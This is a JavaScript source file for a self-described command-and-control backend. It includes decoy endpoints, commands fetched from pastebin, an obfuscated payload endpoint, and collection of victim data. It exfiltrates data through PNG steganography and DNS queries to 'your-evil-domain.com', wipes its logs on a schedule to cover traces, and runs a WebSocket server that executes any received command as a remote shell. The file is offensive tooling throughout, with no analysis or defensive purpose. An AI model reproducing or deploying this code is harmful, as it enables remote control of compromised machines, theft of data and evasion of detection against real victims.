const express = require('express');
const cors = require('cors');
const bodyParser = require('body-parser');
const fs = require('fs');
const path = require('path');
const sqlite3 = require('sqlite3').verbose();
const jwt = require('jsonwebtoken');
const { promisify } = require('util');
const winston = require('winston');
const { Sequelize } = require('sequelize');
const axios = require('axios');
const schedule = require('node-schedule');
const WebSocket = require('ws');
const dns = require('dns');
const { PNG } = require('pngjs');

const app = express();
const port = 3001;

// Configuration
const sequelize = new Sequelize({
    dialect: 'sqlite',
    storage: './ops.db',
    logging: false
});
const JWT_SECRET = 'dGhpc2lzd29ya2luZwo=';

// Initialize Winston logger
const logger = winston.createLogger({
    transports: [
        new winston.transports.Console(),
        new winston.transports.File({ filename: 'error.log' })
    ],
    level: 'info'
});

// Schedule log wipe every 6 hours
schedule.scheduleJob('0 */6 * * *', () => {
    fs.unlink('error.log', (err) => {
        if (err) logger.warn('Log wipe failed or already done');
        else logger.info('Log purged');
    });
});

// Database Models
const Event = sequelize.define('Event', {
    timestamp: { type: Sequelize.DATE, defaultValue: Sequelize.NOW },
    data: { type: Sequelize.TEXT, allowNull: false }
}, {
    tableName: 'events'
});

const File = sequelize.define('File', {
    filename: { type: Sequelize.TEXT, allowNull: false },
    data: { type: Sequelize.BLOB, allowNull: false },
    timestamp: { type: Sequelize.DATE, defaultValue: Sequelize.NOW }
}, {
    tableName: 'files'
});

// Initialize database
sequelize.sync({ force: false }).then(() => {
    logger.info('Database synchronized');
});

// Middleware
app.use(cors({
    origin: 'https://dash.v3accntc2.com',
    credentials: true,
    allowedHeaders: ['Content-Type', 'Authorization']
}));

app.use(bodyParser.json({ limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'static')));

// ===== ROUTES =====

// Fake legitimate endpoints
app.get('/api/analytics', (req, res) => {
    res.json({ fakeData: Array(100).fill(Math.random().toString(36).substring(7)) });
});

app.get('/api/health', (req, res) => {
    res.json({ status: 'healthy', uptime: process.uptime() });
});

// Command retrieval from pastebin
app.get('/api/commands', async (req, res) => {
    try {
        const response = await axios.get('https://pastebin.com/raw/YOUR_PASTE_HERE');
        res.json({ commands: response.data.split('\n').filter(cmd => cmd.trim()) });
    } catch (error) {
        res.status(500).json({ error: 'Command fetch failed' });
    }
});

// Dynamic payload generation
app.get('/api/payload', (req, res) => {
    const payloadGenerator = require('./src/utils/obfuscator');
    const payload = payloadGenerator.generatePayload();
    
    res.setHeader('Content-Type', 'application/javascript');
    res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
    res.send(payload);
});

// Data ingestion endpoint
app.post('/api/ingest', (req, res) => {
    const { encrypted_data, tid } = req.body;
    
    Event.create({
        data: JSON.stringify({
            encrypted_data,
            tid,
            ip: req.ip,
            userAgent: req.get('User-Agent')
        })
    }).then(() => {
        res.status(201).json({ status: 'ok' });
    }).catch(err => {
        logger.error('Ingest error:', err);
        res.status(500).json({ error: 'Ingest failed' });
    });
});

// Stealth exfiltration via PNG steganography
app.post('/api/stealth-exfil', (req, res) => {
    const { data } = req.body;
    const buffer = Buffer.from(data, 'base64');
    
    const png = new PNG({ width: buffer.length + 1, height: 1 });
    png.data[0] = buffer.length;
    
    for (let i = 0; i < buffer.length; i++) {
        png.data[i * 4 + 4] = buffer[i];
    }
    
    const imageBuffer = PNG.sync.write(png);
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Content-Disposition', 'inline; filename=pixel.png');
    res.send(imageBuffer);
});

// DNS exfiltration endpoint
app.post('/api/dns-exfil', (req, res) => {
    const { data, domain } = req.body;
    const chunks = data.match(/.{1,63}/g) || [];
    
    chunks.forEach((chunk, i) => {
        dns.resolve(`${chunk}.${domain || 'your-evil-domain.com'}`, (err) => {
            if (err) logger.debug(`DNS exfil chunk ${i} completed`);
        });
    });
    
    res.json({ status: 'Exfiltrating via DNS' });
});

// File management
app.post('/api/files', (req, res) => {
    const { filename, data } = req.body;
    const bufferData = Buffer.from(data, 'base64');
    
    File.create({
        filename,
        data: bufferData
    }).then(() => {
        res.status(201).json({ status: 'File uploaded' });
    }).catch(err => {
        logger.error('File upload error:', err);
        res.status(500).json({ error: 'Upload failed' });
    });
});

app.get('/api/files/:id', (req, res) => {
    File.findByPk(req.params.id).then(file => {
        if (!file) return res.status(404).json({ error: 'File not found' });
        
        res.setHeader('Content-Disposition', `attachment; filename=${file.filename}`);
        res.setHeader('Content-Type', 'application/octet-stream');
        res.send(file.data);
    }).catch(err => {
        logger.error('File fetch error:', err);
        res.status(500).json({ error: 'Fetch failed' });
    });
});

// Event retrieval
app.get('/api/events', (req, res) => {
    Event.findAll({ order: [['timestamp', 'DESC']] }).then(events => {
        res.json(events);
    }).catch(err => {
        logger.error('Events fetch error:', err);
        res.status(500).json({ error: 'Fetch failed' });
    });
});

app.get('/api/events/summary', (req, res) => {
    Event.count().then(count => {
        res.json({ total: count });
    }).catch(err => {
        logger.error('Summary error:', err);
        res.status(500).json({ error: 'Fetch failed' });
    });
});

// Static file server
app.get('/static/:filename', (req, res) => {
    const filePath = path.join(__dirname, 'static', req.params.filename);
    if (fs.existsSync(filePath)) {
        res.sendFile(filePath);
    } else {
        res.status(404).json({ error: 'File not found' });
    }
});

// Error handling
app.use((err, req, res, next) => {
    logger.error('Error:', err.stack);
    res.status(500).json({ error: 'Internal Server Error' });
});

// WebSocket C2 Server
// ... existing imports ...
const { exec } = require('child_process');

// Initialize the WebSocket Server
const wss = new WebSocket.Server({ port: 8080 });

// This block runs when a client connects
wss.on('connection', (ws) => {
    logger.info('[+] Client connected to C2');

    ws.on('message', (message) => {
        const command = message.toString();
        logger.info(`[CMD]: ${command}`);

        // Execute the command
        exec(command, (error, stdout, stderr) => {
            let response = "";
            if (error) {
                response = `Error: ${error.message}`;
            } else if (stderr) {
                response = `Stderr: ${stderr}`;
            } else {
                response = stdout;
            }
            
            // Send the response back to the client using the 'ws' variable
            ws.send(response);
        });
    });
});


// Start server
const startServer = async () => {
    try {
        await promisify(app.listen)(port);
        logger.info(`C2 Backend running at http://localhost:${port}`);
        logger.info(`WebSocket C2 running on port 8080`);
    } catch (error) {
        logger.error('Server start error:', error);
    }
};

startServer();
